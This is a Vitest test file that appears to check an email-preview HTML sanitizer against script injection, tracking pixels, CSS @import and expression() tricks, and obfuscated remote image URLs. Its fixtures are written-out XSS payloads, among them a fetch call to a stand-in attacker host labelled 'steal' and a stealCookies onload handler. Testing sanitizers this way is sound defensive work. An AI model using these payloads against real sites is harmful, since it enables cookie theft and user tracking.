import { describe, expect, it } from 'vitest';
import { cleanCss, sanitizePreviewHtml } from '../src/preview.js';

const HOSTILE = `<!doctype html>
<html lang="en">
<head>
  <style>
    @import url("https://evil.example/track.css");
    body { background: url('https://evil.example/pixel?ip=1'); color: #222; }
  </style>
</head>
<body onload="stealCookies()">
  <script>fetch('https://evil.example/steal')</script>
  <noscript><img src="https://evil.example/noscript.png"></noscript>
  <iframe src="https://evil.example/frame"></iframe>
  <object data="https://evil.example/x.swf"></object>
  <embed src="https://evil.example/x.swf">
  <form action="https://evil.example/post"><input name="x"><button>Go</button></form>
  <table role="presentation" width="600" cellpadding="0" cellspacing="0" style="border-collapse:collapse">
    <tr><td style="padding:12px;color:#333333">Hi {{firstName}}</td></tr>
  </table>
  <img src="https://cdn.example.com/assets/abc.png" alt="Logo" onerror="alert(1)">
  <a href="javascript:alert(2)" onclick="alert(3)">click</a>
</body>
</html>`;

describe('sanitizePreviewHtml — §8.1 policy', () => {
  it('removes script-bearing elements and event handlers', () => {
    const clean = sanitizePreviewHtml(HOSTILE);
    expect(clean).not.toMatch(/<script/i);
    expect(clean).not.toMatch(/<iframe/i);
    expect(clean).not.toMatch(/<object/i);
    expect(clean).not.toMatch(/<embed/i);
    expect(clean).not.toMatch(/<form/i);
    expect(clean).not.toMatch(/<input/i);
    expect(clean).not.toMatch(/<button/i);
    expect(clean).not.toMatch(/onerror/i);
    expect(clean).not.toMatch(/onload/i);
    expect(clean).not.toMatch(/onclick/i);
    expect(clean).not.toMatch(/javascript:/i);
    expect(clean).not.toContain('stealCookies');
  });

  it('preserves table markup and inline styles used by email layouts', () => {
    const clean = sanitizePreviewHtml(HOSTILE);
    expect(clean).toContain('<table');
    expect(clean).toContain('role="presentation"');
    expect(clean).toContain('<tr>');
    expect(clean).toContain('<td');
    expect(clean).toContain('style="padding:12px;color:#333333"');
    expect(clean).toContain('Hi {{firstName}}');
  });

  it('drops every <style> element and its contents (H3)', () => {
    const clean = sanitizePreviewHtml(HOSTILE);
    expect(clean).not.toMatch(/<style/i);
    expect(clean).not.toMatch(/@import/i);
    expect(clean).not.toMatch(/url\s*\(/i);
    expect(clean).not.toContain('evil.example');
    expect(clean).not.toContain('color: #222');
  });

  it('neutralises @import, expression() and url(javascript:) in every form (H3)', () => {
    const payloads = [
      '<html><head></head><body><style>@import"https://evil.example/b.css";</style><p>hi</p></body></html>',
      '<html><head></head><body><style>@import url("https://evil.example/b.css");</style><p>hi</p></body></html>',
      '<html><body><style>p{width:expression(alert(1));background:url(javascript:alert(2))}</style><p style="width:expression(alert(3));background:url(javascript:alert(4))">x</p></body></html>',
      '<html><body><p style="background:url(https://evil.example/pixel.png)">x</p></body></html>',
    ];
    for (const payload of payloads) {
      const clean = sanitizePreviewHtml(payload);
      expect(clean).not.toMatch(/<style/i);
      expect(clean).not.toMatch(/@import/i);
      expect(clean).not.toMatch(/expression\s*\(/i);
      expect(clean).not.toMatch(/url\s*\(/i);
      expect(clean).not.toContain('evil.example');
      expect(clean).not.toContain('javascript:');
    }
  });

  it('rewrites http(s) images to the same-origin proxy (D1 / §8.3)', () => {
    const clean = sanitizePreviewHtml(HOSTILE);
    expect(clean).not.toMatch(/<img[^>]+src\s*=\s*["']?https?:/i);
    expect(clean).toContain(
      'src="/api/v1/preview/image?u=https%3A%2F%2Fcdn.example.com%2Fassets%2Fabc.png"',
    );
    expect(clean).not.toContain('data-blocked-src');
    expect(clean).not.toContain('blocked-image');
    // Display attributes survive so the layout still looks like the email.
    expect(clean).toContain('alt="Logo"');
  });

  it('allows only same-origin and data: images in the preview CSP', () => {
    const clean = sanitizePreviewHtml(HOSTILE);
    expect(clean).toContain("img-src 'self' data:");
    expect(clean).not.toMatch(/img-src[^;"]*https:/i);
  });

  it('keeps data: URI images so nothing needs a network request', () => {
    const clean = sanitizePreviewHtml(
      '<html><body><img src="data:image/png;base64,iVBORw0KGgo=" alt="pixel"></body></html>',
    );
    expect(clean).toContain('<img');
    expect(clean).toContain('src="data:image/png;base64,iVBORw0KGgo="');
  });

  it('routes entity-encoded remote images through the proxy (SEC-20)', () => {
    const payloads = [
      ['<img src="&#104;ttp://127.0.0.1:8899/reg-entity.png">', 'http://127.0.0.1:8899/reg-entity.png'],
      ['<img src="http&#58;//127.0.0.1:8899/reg-colon.png">', 'http://127.0.0.1:8899/reg-colon.png'],
      ['<img src="&#x68;ttp&#x3a;//127.0.0.1:8899/hex.png">', 'http://127.0.0.1:8899/hex.png'],
      ['<img src="&#104;ttps://evil.example/e.png">', 'https://evil.example/e.png'],
    ] as const;
    for (const [payload, original] of payloads) {
      const clean = sanitizePreviewHtml(payload);
      expect(clean, payload).toContain(
        `src="/api/v1/preview/image?u=${encodeURIComponent(original)}"`,
      );
      expect(clean, payload).not.toMatch(/<img[^>]*\ssrc\s*=\s*["']?(?:https?:)?\/\//i);
      expect(clean, payload).not.toContain('data-blocked-src');
    }
  });

  it('proxies whitespace- and backslash-obfuscated remote images but blocks protocol-relative ones (SEC-20)', () => {
    const proxied = [
      ['<img src="http:\\\\127.0.0.1:8899\\bs.png">', 'http://127.0.0.1:8899/bs.png'],
      ['<img src="ht\ntp://127.0.0.1:8899/nl.png">', 'http://127.0.0.1:8899/nl.png'],
      ['<img src="http://127.0.0.1:8899/tab.png&#x20;">', 'http://127.0.0.1:8899/tab.png'],
    ] as const;
    for (const [payload, original] of proxied) {
      const clean = sanitizePreviewHtml(payload);
      expect(clean, payload).toContain(
        `src="/api/v1/preview/image?u=${encodeURIComponent(original)}"`,
      );
      expect(clean, payload).not.toMatch(/<img[^>]*\ssrc\s*=\s*["']?(?:https?:)?\/\//i);
    }

    // No scheme means nothing the proxy could validate: keep the inert block.
    const protocolRelative = sanitizePreviewHtml('<img src="//127.0.0.1:8899/pr.png">');
    expect(protocolRelative).toContain('data-blocked-src="//127.0.0.1:8899/pr.png"');
    expect(protocolRelative).not.toMatch(/<img/i);
  });

  it('leaves no http(s) URL in an attribute the browser would fetch', () => {
    const clean = sanitizePreviewHtml(HOSTILE);
    expect(clean).not.toMatch(/\s(?:src|href|poster|action|data)\s*=\s*["'][^"']*(?:https?:)?\/\//i);
  });

  it('always emits exactly one CSP meta even when the template mentions it (H1)', () => {
    const attacker = `<!doctype html><html><head><title>b</title></head>
      <body><div title="Content-Security-Policy">x</div></body></html>`;
    const clean = sanitizePreviewHtml(attacker);
    expect(clean).toContain('http-equiv="Content-Security-Policy"');
    expect(clean.match(/http-equiv="Content-Security-Policy"/gi) ?? []).toHaveLength(1);
    expect(clean).toContain("default-src 'none'");
  });

  it('replaces a pre-existing CSP meta instead of appending a second', () => {
    const dirty = `<!doctype html><html><head>
      <meta http-equiv="Content-Security-Policy" content="default-src *">
      </head><body>hi</body></html>`;
    const clean = sanitizePreviewHtml(dirty);
    expect(clean.match(/http-equiv="Content-Security-Policy"/gi) ?? []).toHaveLength(1);
    expect(clean).not.toContain('default-src *');
  });

  it('creates a <head> when the template has none', () => {
    const clean = sanitizePreviewHtml('<div>fragment</div>');
    expect(clean).toMatch(/^<head><meta http-equiv="Content-Security-Policy"/);
    expect(clean).toContain('<div>fragment</div>');
  });

  it('is idempotent for already-sanitized markup', () => {
    const once = sanitizePreviewHtml(HOSTILE);
    const twice = sanitizePreviewHtml(once);
    expect(twice).toBe(once);
  });

  it('cleanCss strips imports (with or without whitespace) and expressions', () => {
    const css =
      '@import"x.css";@import url(y.css); p { width: expression(alert(1)); background: url("https://x") }';
    const cleaned = cleanCss(css);
    expect(cleaned).not.toMatch(/@import/);
    expect(cleaned).not.toMatch(/expression\s*\(/);
    expect(cleaned).not.toMatch(/url\s*\(/);
    expect(cleaned).toContain('background: none');
  });
});
